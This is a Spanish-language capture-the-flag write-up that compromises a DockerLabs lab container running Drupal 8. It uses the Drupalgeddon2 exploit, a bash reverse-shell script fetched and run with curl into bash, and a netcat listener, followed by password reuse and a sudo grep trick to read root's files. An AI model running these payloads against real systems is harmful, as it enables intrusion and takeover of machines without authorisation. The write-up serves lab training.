---
title: FindYourStyle DockerLabs WriteUp
published: true
---

El dia de hoy resolveremos la maquina ***FindYourStyle*** de la plataforma de ***DockerLabs***

Empezaremos haciendo el reconocimiento inicial con nuestra querida herramienta de confianza `nmap`

```bash
nmap -p- -sS --min-rate 5000 --open -vvv -n -Pn 172.17.0.2 -oG allPorts

PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
```
- **`-p-`**: Escanea el rango completo de puertos.                                         
- **`-sS`**: TCP SYN Scan.                                                 
- **`--min-rate 5000`**: Envía 5000 paquetes por segundo.                                  
- **`--open`**: Filtro de estado.                                                          
- **`-vvv`**: Verbosidad alta.                                                             
- **`-n`**: Evita la resolución DNS.                                                       
- **`-Pn`**: Omite el descubrimiento de hosts.                                             
- **`172.17.0.2`**: Objetivo.                                                              
- **`-oG allPorts`**: Guarda el escaneo en un fichero grepeable.

Procedemos a ver la web

![captura1](/assets/FindYourStyle/cap1.png)

Vemos la pagina de un `Drupal` y `Wappalyzer` nos reporta `Drupal 8`

Buscando esa version podemos llegar a este exploit ![https://www.exploit-db.com/exploits/44448](Drupalgeddon2 RCE)

Probemos el script

```bash
python3 exploit.py
################################################################
# Proof-Of-Concept for CVE-2018-7600
# by Vitalii Rudnykh
# Thanks by AlbinoDrought, RicterZ, FindYanot, CostelSalanders
# https://github.com/a2u/CVE-2018-7600
################################################################
Provided only for educational or information purposes

Enter target url (example: https://domain.ltd/): http://172.17.0.2/

Check: http://172.17.0.2/hello.txt

❯ curl http://172.17.0.2/hello.txt
;-)
```
Funciona, configuremos un proxy en el script para pasarlo por `BurpSuite` y modificarlo a gusto

```bash
proxies = {'http': 'http://127.0.0.1:8080'}
```
Corremos una vez mas el script con nuestro `BurpSuite` en escucha y capturamos la peticion y posteriormente la enviaremos al `Repeater`

![captura2](/assets/FindYourStyle/cap2.png)

Podemos ver como el servidor nos devuelve `www-data`, justo la respuesta de el whoami de nuesto exploit
Obtengamos una revshell, en mi maquina atacante creare un fichero que se llame `index.html` donde el contenido sera el siguiente

```bash
#!/bin/bash

bash -c "bash -i >& /dev/tcp/192.168.1.118/443 0>&1"
```

Crearemos un servidor con python de la siguiente forma

```bash
python3 -m http.server 80

Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```
Y en BurpSuite cambiaremos el `whoami` por `curl 192.168.1.118|bash` y pondemos nuestro `netcat` en escucha y al enviar la peticion en BurpSuite obtendremos nuestra revshell

```bash
nc -lnvp 443
listening on [any] 443 ...
connect to [192.168.1.118] from (UNKNOWN) [172.17.0.2] 57262
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
www-data@01eb4d703d95:/var/www/html$
```
Haremos el tratamiento de la TTY para poder trabajar comodamente

```bash
script /dev/null -c bash
ctrl + z 
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 48 columns 182
```

Al buscar otros usuarios vemos que existe uno que se llama `ballenita`
Al buscar archivos de configuracion donde pueden existir alguna credencial en texto claro llegamos a `/var/www/html/sites/default/settings.php`
Leemos el fichero y vemos credenciales para conectarnos a la base de datos pero... Y si yo no me quiero conectar a la base de datos que?
Probemos reutilizacion de contraseñas

```bash
www-data@01eb4d703d95:/var/www/html/sites/default$ su ballenita
Password: `ballenitafeliz`
ballenita@01eb4d703d95:/var/www/html/sites/default$ whoami
ballenita
ballenita@01eb4d703d95:/var/www/html/sites/default$
```

Bien, ahora a escalar hacia `root` si hacemos `sudo -l` podemos ver lo siguente

```bash
ballenita@01eb4d703d95:/var/www/html/sites/default$ sudo -l
Matching Defaults entries for ballenita on 01eb4d703d95:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ballenita may run the following commands on 01eb4d703d95:
    (root) NOPASSWD: /bin/ls, /bin/grep
ballenita@01eb4d703d95:/var/www/html/sites/default$
```
Podemos ejecutar `ls` y `grep` como el usuario `root` podriamos usarlo para listar recursos a los que no tengamos acceso, como el directorio de root quizas y encontramos un .ssh que nos pueda servir algo curioso que veamos, hagamoslo


```bash
ballenita@01eb4d703d95:/var/www/html/sites/default$ sudo ls /root
secretitomaximo.txt
ballenita@01eb4d703d95:/var/www/html/sites/default$
```

Ojo, que es esa cosilla de ahi?, recordemos que no podemos hacer `cat` pero con `grep` hay una forma de poder ver el contenido de ese fichero

```bash
ballenita@01eb4d703d95:/var/www/html/sites/default$ sudo grep "" /root/secretitomaximo.txt
nobodycanfindthispasswordrootrocks
ballenita@01eb4d703d95:/var/www/html/sites/default$
```

Encontramos una contraseña, sera de root???

```bash
ballenita@01eb4d703d95:/var/www/html/sites/default$ su root
Password:
root@01eb4d703d95:/var/www/html/sites/default# whoami
root
root@01eb4d703d95:/var/www/html/sites/default# id
uid=0(root) gid=0(root) groups=0(root)
root@01eb4d703d95:/var/www/html/sites/default# 
```

Y listo, una maquina mas que no se nos puede resistir, facilito 
